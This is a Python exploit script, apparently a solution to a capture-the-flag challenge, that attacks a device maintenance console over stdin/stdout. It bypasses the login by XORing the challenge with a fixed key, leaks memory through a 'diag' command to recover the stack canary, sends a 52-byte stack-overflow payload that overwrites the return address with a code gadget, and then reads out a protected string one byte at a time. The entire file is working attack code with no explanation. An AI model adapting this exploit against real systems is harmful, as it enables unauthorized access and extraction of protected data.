import sys,os,re,time,select,binascii

def rd(t=2.0,until=b'maint> '):
    out=b'';end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([0],[],[],0.1)
        if r:
            d=os.read(0,65536)
            if not d:break
            out+=d
            if out.endswith(until):break
    return out

def cmd(c,t=2.0):
    os.write(1,(c+'\n').encode())
    o=rd(t)
    sys.stderr.write('> %s\n%r\n'%(c,o))
    return o

def login():
    o=cmd('login')
    m=re.search(rb'challenge: ([0-9a-f]{8})',o)
    if not m: return False
    ch=int(m.group(1),16)
    o=cmd('login %08x'%(ch^0x5a6b7c8d))
    return b'granted' in o

rd()
login()

o = cmd('diag 80 %s'%('00'*0x10), 3.0)
m = re.search(rb'RX\[80\]: ([0-9a-f]+)', o)
leak = bytes.fromhex(m.group(1).decode())
canary_bytes = leak[0x40:0x44]
sys.stderr.write('canary=%s\n'%canary_bytes.hex())

GADGET = (0x3b0 | 1)
ret = GADGET.to_bytes(4,'little')

def build_payload(idx_byte):
    buf = bytearray(52)
    buf[0] = idx_byte
    for i in range(1,32):
        buf[i] = 0x41
    buf[32:36] = canary_bytes
    buf[36:40] = b'BBBB'
    buf[40:44] = (3).to_bytes(4,'little')
    buf[44:48] = b'DDDD'
    buf[48:52] = ret
    return bytes(buf)


import re as _re
o=cmd('setcfg '+build_payload(0).hex()) if 'cmd' in globals() else None
sys.stderr.write('AFTER SETCFG: %r\n'%(o,))
o=cmd('status');sys.stderr.write('STATUS %r\n'%o)
out=''
for i in range(0x20,0x80):
    o=cmd('setting %02x'%i)
    m=_re.search(r'value: ([0-9a-f]+)',o.decode('latin1') if isinstance(o,bytes) else o)
    if not m: sys.stderr.write('stop %02x %r\n'%(i,o));break
    v=int(m.group(1),16)
    if v==0: break
    out+=chr(v)
sys.stderr.write('PROT='+out+'\n')
